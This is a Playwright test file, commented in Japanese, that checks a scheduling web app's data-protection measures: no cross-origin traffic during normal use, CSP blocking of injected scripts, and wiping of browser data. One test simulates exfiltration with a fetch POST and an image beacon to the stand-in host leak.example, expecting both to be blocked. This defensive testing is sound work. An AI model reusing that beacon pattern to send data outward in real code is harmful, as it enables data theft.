import { test, expect, type Page } from "@playwright/test";
import { openEditor } from "./openEditor";

// 情報漏えい対策（docs/data-protection.md）の自動確認。
// - 工程データはブラウザの外へ送らない（通常操作で同一オリジン以外へ通信しない）
// - 本番ビルドの CSP（vite.config.ts）が、混入スクリプトによる外部送信を遮断する
// - 「このブラウザのデータをすべて消去」で保存データと設定が消える

async function recordCspViolations(page: Page) {
  await page.addInitScript(() => {
    (window as any).__cspViolations = [];
    document.addEventListener("securitypolicyviolation", (e) =>
      (window as any).__cspViolations.push(`${e.effectiveDirective} ${e.blockedURI}`),
    );
  });
}

const violations = (page: Page) =>
  page.evaluate(() => (window as any).__cspViolations as string[]);

test("通常操作（編集・表示切替・書出し/取込）で外部へ通信しない", async ({ page, baseURL }) => {
  const origin = new URL(baseURL!).origin;
  const requests: string[] = [];
  page.on("request", (r) => requests.push(r.url()));
  await recordCspViolations(page);

  await page.goto("/");
  await expect(page.getByTestId("savebadge")).toHaveText(/保存済み/);
  const csp = await page
    .locator('meta[http-equiv="Content-Security-Policy"]')
    .getAttribute("content");
  expect(csp).toContain("connect-src 'self'");
  expect(csp).toContain("script-src 'self'");
  await expect(page.locator('meta[name="referrer"]')).toHaveAttribute("content", "same-origin");

  await openEditor(page);
  await page.waitForFunction(() => !!(window as any).__APP);
  await page.evaluate(() => {
    const app = (window as any).__APP.getState();
    const a = app.addTask({ wbsCode: "88", name: "PRIVA", durationDays: 4 }, { edit: false });
    const b = app.addTask({ wbsCode: "88", name: "PRIVB", durationDays: 2 }, { edit: false });
    app.addDependencyChecked(a.id, b.id);
    app.setSelection({ taskId: null });
  });
  const nav = page.getByRole("navigation", { name: "メインナビゲーション" });
  for (const name of ["ガントチャート", "タスク一覧", "依存関係"]) {
    await nav.getByRole("button", { name, exact: true }).click();
  }
  await page.getByTestId("data-menu").click();
  const [download] = await Promise.all([
    page.waitForEvent("download"),
    page.getByRole("button", { name: /MS Project XMLを書き出す/ }).click(),
  ]);
  await page.getByTestId("mspdi-file").setInputFiles((await download.path())!);
  await page.getByTestId("mspdi-import-apply").click();
  await expect
    .poll(() =>
      page.evaluate(() =>
        (window as any).__APP.getState().tasks.some((t: any) => t.name === "PRIVA"),
      ),
    )
    .toBe(true);
  await expect
    .poll(() => page.evaluate(() => (window as any).__APP.getState().saveStatus))
    .toBe("saved");

  const external = requests.filter(
    (u) => !u.startsWith("data:") && !u.startsWith("blob:") && new URL(u).origin !== origin,
  );
  expect(external).toEqual([]);
  expect(await violations(page)).toEqual([]);
});

test("混入スクリプトが外部へ送ろうとしても CSP で遮断される", async ({ page }) => {
  // CSP が効いていなければ届いてしまう受け口を用意し、実際に届かないことを確かめる。
  let reached = 0;
  await page.route("https://leak.example/**", (route) => {
    reached++;
    return route.fulfill({ status: 200, body: "ok" });
  });
  await recordCspViolations(page);
  await page.goto("/");
  await expect(page.getByTestId("savebadge")).toHaveText(/保存済み/);

  const result = await page.evaluate(async () => {
    const out: Record<string, string> = {};
    try {
      await fetch("https://leak.example/fetch", { method: "POST", mode: "no-cors", body: "x" });
      out.fetch = "sent";
    } catch {
      out.fetch = "blocked";
    }
    const img = new Image();
    out.img = await new Promise<string>((resolve) => {
      img.onload = () => resolve("sent");
      img.onerror = () => resolve("blocked");
      img.src = "https://leak.example/pixel.png";
    });
    return out;
  });
  expect(result).toEqual({ fetch: "blocked", img: "blocked" });
  expect(reached).toBe(0);
  const v = await violations(page);
  expect(v.some((s) => s.startsWith("connect-src"))).toBe(true);
  expect(v.some((s) => s.startsWith("img-src"))).toBe(true);
});

test("このブラウザのデータをすべて消去: 保存データと設定が消える", async ({ page }) => {
  await page.goto("/");
  await expect(page.getByTestId("savebadge")).toHaveText(/保存済み/);
  await page.waitForFunction(() => !!(window as any).__APP);
  await page.evaluate(() => {
    const app = (window as any).__APP.getState();
    app.addTask({ wbsCode: "99", name: "WIPEME", durationDays: 1 }, { edit: false });
    app.setMe("消去テスト課");
  });
  await expect
    .poll(() => page.evaluate(() => (window as any).__APP.getState().saveStatus))
    .toBe("saved");
  const hasWipeMe = () =>
    page.evaluate(() =>
      (window as any).__APP.getState().tasks.some((t: any) => t.name === "WIPEME"),
    );

  // 再読込しても残っている（＝ブラウザに保存されている）ことを先に確かめる。
  await page.reload();
  await expect(page.getByTestId("savebadge")).toHaveText(/保存済み/);
  await page.waitForFunction(() => !!(window as any).__APP);
  expect(await hasWipeMe()).toBe(true);
  expect(await page.evaluate(() => localStorage.getItem("epc-app-me"))).toBe("消去テスト課");

  await page.getByRole("button", { name: "ワークスペース設定", exact: true }).click();
  await expect(page.getByRole("dialog", { name: "プロジェクト設定" })).toBeVisible();
  page.once("dialog", (d) => d.accept());
  await Promise.all([
    page.waitForEvent("load"),
    page.getByTestId("wipe-browser-data").click(),
  ]);

  await expect(page.getByTestId("savebadge")).toHaveText(/保存済み/);
  await page.waitForFunction(() => !!(window as any).__APP);
  expect(await hasWipeMe()).toBe(false);
  expect(await page.evaluate(() => localStorage.getItem("epc-app-me"))).toBeNull();
});
